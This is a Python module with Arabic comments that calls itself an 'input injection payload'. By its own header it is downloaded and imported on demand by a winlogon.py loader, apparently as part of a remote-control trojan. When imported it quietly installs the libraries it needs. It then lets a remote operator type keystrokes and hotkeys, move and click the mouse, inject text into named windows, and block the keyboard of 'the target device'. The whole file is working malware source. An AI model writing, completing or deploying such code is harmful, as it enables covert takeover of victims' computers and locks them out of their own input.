# ============================================================
# keyboard_injection.py
# Modular Input Injection Payload
# ============================================================
# موديول مستقل تماماً — لا يحتوي على أي اتصال بتيليجرام
# ولا أي كود من winlogon.py.
# يُنزّل ويُستورد ديناميكياً من winlogon.py عند الحاجة فقط.
# ============================================================

import os
import sys
import time
import subprocess


# ============================================================
# تثبيت المكتبات المطلوبة تلقائياً (إن لزم)
# ============================================================
REQUIRED_LIBS = ["keyboard", "pyautogui", "pygetwindow"]


def ensure_installed():
    """التأكد من وجود المكتبات المطلوبة، وتثبيتها إن لم تكن موجودة."""
    for lib in REQUIRED_LIBS:
        try:
            __import__(lib)
        except ImportError:
            try:
                subprocess.check_call(
                    [sys.executable, "-m", "pip", "install", "--quiet", lib],
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL,
                )
            except Exception:
                pass
    return True


# استدعاء التثبيت عند الاستيراد (مرة واحدة)
try:
    ensure_installed()
except Exception:
    pass


# ============================================================
# 1. حقن نص عادي
# ============================================================
def inject_keys(text):
    """كتابة نص عادي على لوحة مفاتيح الجهاز المستهدف."""
    try:
        import keyboard
        keyboard.write(text)
        return True, "تم حقن النص."
    except Exception as e:
        return False, f"فشل حقن النص: {e}"


# ============================================================
# 2. كتابة نص بطيئة (حرفاً حرفاً)
# ============================================================
def inject_keys_slow(text, delay=0.05):
    """كتابة النص حرفاً حرفاً مع تأخير بين الأحرف."""
    try:
        import keyboard
        for ch in text:
            keyboard.write(ch)
            time.sleep(delay)
        return True, "تم الحقن البطيء."
    except Exception as e:
        return False, f"فشل الحقن البطيء: {e}"


# ============================================================
# 3. ضغط مفتاح خاص
# ============================================================
def press_key(key):
    """ضغط مفتاح خاص (enter, tab, esc, f1-f12, ...)."""
    try:
        import keyboard
        keyboard.press_and_release(key)
        return True, f"تم ضغط المفتاح: {key}"
    except Exception as e:
        return False, f"فشل ضغط المفتاح: {e}"


# ============================================================
# 4. اختصار مركب
# ============================================================
def hotkey(keys_combo):
    """اختصار مركب (مثل ctrl+shift+esc أو win+r أو alt+tab)."""
    try:
        import keyboard
        keyboard.send(keys_combo)
        return True, f"تم إرسال الاختصار: {keys_combo}"
    except Exception as e:
        return False, f"فشل الاختصار: {e}"


# ============================================================
# 5. تحريك مؤشر الفأرة
# ============================================================
def mouse_move(x, y, duration=0.3):
    """تحريك مؤشر الفأرة إلى إحداثيات (x, y)."""
    try:
        import pyautogui
        pyautogui.moveTo(int(x), int(y), duration=duration)
        return True, f"تم تحريك المؤشر إلى ({x}, {y})."
    except Exception as e:
        return False, f"فشل تحريك المؤشر: {e}"


# ============================================================
# 6. نقر الفأرة
# ============================================================
def mouse_click(button="left", clicks=1):
    """نقر الفأرة (left/right/middle) بعدد مرات."""
    try:
        import pyautogui
        for _ in range(int(clicks)):
            pyautogui.click(button=button)
            time.sleep(0.1)
        return True, f"تم النقر ({button}) ×{clicks}."
    except Exception as e:
        return False, f"فشل النقر: {e}"


# ============================================================
# 7. تمرير الفأرة
# ============================================================
def mouse_scroll(amount):
    """تمرير الفأرة (قيمة موجبة = للأعلى، سالبة = للأسفل)."""
    try:
        import pyautogui
        pyautogui.scroll(int(amount))
        return True, f"تم التمرير: {amount}"
    except Exception as e:
        return False, f"فشل التمرير: {e}"


# ============================================================
# 8. لصق من الحافظة (Ctrl+V)
# ============================================================
def paste_from_clipboard():
    """لصق محتوى الحافظة الحالي."""
    try:
        import keyboard
        keyboard.press_and_release("ctrl+v")
        return True, "تم اللصق من الحافظة."
    except Exception as e:
        return False, f"فشل اللصق: {e}"


# ============================================================
# 9. تعطيل لوحة المفاتيح مؤقتاً
# ============================================================
def block_keyboard(seconds=10):
    """تعطيل لوحة المفاتيح لمدة محددة (ثوانٍ)."""
    try:
        import keyboard
        keyboard.block_key("all")
        time.sleep(float(seconds))
        keyboard.unblock_key("all")
        return True, f"تم تعطيل لوحة المفاتيح لمدة {seconds} ثانية."
    except Exception as e:
        return False, f"فشل التعطيل: {e}"


# ============================================================
# 10. حقن نص في نافذة معينة
# ============================================================
def inject_to_window(title, text):
    """تنشيط نافذة بعنوان معين ثم حقن النص فيها."""
    try:
        import pygetwindow as gw
        import keyboard
        wins = gw.getWindowsWithTitle(title)
        if not wins:
            return False, f"لم يتم العثور على نافذة بعنوان: {title}"
        win = wins[0]
        try:
            win.activate()
        except Exception:
            pass
        time.sleep(0.3)
        keyboard.write(text)
        return True, f"تم الحقن في النافذة: {title}"
    except Exception as e:
        return False, f"فشل الحقن في النافذة: {e}"
